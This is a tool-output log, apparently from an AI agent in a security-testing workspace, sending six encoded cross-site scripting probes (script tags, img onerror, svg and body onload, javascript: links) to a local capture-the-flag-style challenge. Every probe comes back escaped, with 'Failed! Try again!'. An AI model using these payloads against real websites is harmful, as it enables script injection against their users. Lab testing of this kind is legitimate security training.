  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                                                                                                                                ^~~~~~~                
  24 |                     <input type=text name=name placeholder="Enter your name..." > &lt;script&gt;alert('XSS')&lt;/script&gt;>
  25 |                 </form>
  26 |             </div>


--- Request #3 ---
URL: http://127.0.0.1:32816/page?name=%26lt%3Bsvg+onload%3Dalert%28%27XSS%27%29%26gt%3B
Path: /page?name=%26lt%3Bsvg+onload%3Dalert%28%27XSS%27%29%26gt%3B
HTTPS: false
Status: 200
Size: 925 bytes
Duration: 2240ms
request #3 packet (preview):
GET /page?name=%26lt%3Bsvg+onload%3Dalert%28%27XSS%27%29%26gt%3B HTTP/1.1
Host: 127.0.0.1:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-39393546.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 12:50:40 GMT
Content-Length: 925


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > &lt;svg onload=alert('XSS')&gt;>
                </form>
            </div>
        </div>
    </html>

Keyword Match [Failed]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                                                                                                                                ^~~~~~~                
  24 |                     <input type=text name=name placeholder="Enter your name..." > &lt;svg onload=alert('XSS')&gt;>
  25 |                 </form>
  26 |             </div>


--- Request #4 ---
URL: http://127.0.0.1:32816/page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%26quot%3BXSS%26quot%3B%29%26gt%3B
Path: /page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%26quot%3BXSS%26quot%3B%29%26gt%3B
HTTPS: false
Status: 200
Size: 942 bytes
Duration: 2244ms
request #4 packet (preview):
GET /page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%26quot%3BXSS%26quot%3B%29%26gt%3B HTTP/1.1
Host: 127.0.0.1:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2883326154.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 12:50:40 GMT
Content-Length: 942


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > &lt;img src=x onerror=alert(&quot;XSS&quot;)&gt;>
                </form>
            </div>
        </div>
    </html>

Keyword Match [Failed]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                                                                                                                                ^~~~~~~                
  24 |                     <input type=text name=name placeholder="Enter your name..." > &lt;img src=x onerror=alert(&quot;XSS&quot;)&gt;>
  25 |                 </form>
  26 |             </div>


--- Request #5 ---
URL: http://127.0.0.1:32816/page?name=%26lt%3Bbody+onload%3Dalert%28%27XSS%27%29%26gt%3B
Path: /page?name=%26lt%3Bbody+onload%3Dalert%28%27XSS%27%29%26gt%3B
HTTPS: false
Status: 200
Size: 926 bytes
Duration: 2213ms
request #5 packet (preview):
GET /page?name=%26lt%3Bbody+onload%3Dalert%28%27XSS%27%29%26gt%3B HTTP/1.1
Host: 127.0.0.1:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3318697435.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 12:50:40 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > &lt;body onload=alert('XSS')&gt;>
                </form>
            </div>
        </div>
    </html>

Keyword Match [Failed]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                                                                                                                                ^~~~~~~                
  24 |                     <input type=text name=name placeholder="Enter your name..." > &lt;body onload=alert('XSS')&gt;>
  25 |                 </form>
  26 |             </div>


--- Request #6 ---
URL: http://127.0.0.1:32816/page?name=%26lt%3Ba+href%3Djavascript%3Aalert%28%27XSS%27%29%26gt%3Bx
Path: /page?name=%26lt%3Ba+href%3Djavascript%3Aalert%28%27XSS%27%29%26gt%3Bx
HTTPS: false
Status: 200
Size: 933 bytes
Duration: 2146ms
request #6 packet (preview):
GET /page?name=%26lt%3Ba+href%3Djavascript%3Aalert%28%27XSS%27%29%26gt%3Bx HTTP/1.1
Host: 127.0.0.1:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1373191290.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 12:50:42 GMT
Content-Length: 933


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > &lt;a href=javascript:alert('XSS')&gt;x>
                </form>
            </div>
        </div>
    </html>

Keyword Match [Failed]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                                                                                                                                ^~~~~~~                
  24 |                     <input type=text name=name placeholder="Enter your name..." > &lt;a href=javascript:alert('XSS')&gt;x>
  25 |                 </form>
  26 |             </div>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%26gt%3B | 200 | 932 | 2210ms | 
2 | /page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B | 200 | 935 | 4303ms | 
3 | /page?name=%26lt%3Bsvg+onload%3Dalert%28%27XSS%27%29%26gt%3B | 200 | 925 | 2240ms | 
4 | /page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%26quot%3BXSS%26quot%3B%29%26gt%3B | 200 | 942 | 2244ms | 
5 | /page?name=%26lt%3Bbody+onload%3Dalert%28%27XSS%27%29%26gt%3B | 200 | 926 | 2213ms | 
6 | /page?name=%26lt%3Ba+href%3Djavascript%3Aalert%28%27XSS%27%29%26gt%3Bx | 200 | 933 | 2146ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[200:6]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/59_do_http_request_entity_matrix/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/59_do_http_request_entity_matrix/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/59_do_http_request_entity_matrix/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/59_do_http_request_entity_matrix/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/59_do_http_request_entity_matrix/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/59_do_http_request_entity_matrix/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/19_session_20261130_4b62b/task_react-http12700132816the_main_goal_i-3MpIpAfh/tool_calls/59_do_http_request_entity_matrix/manifest.json)
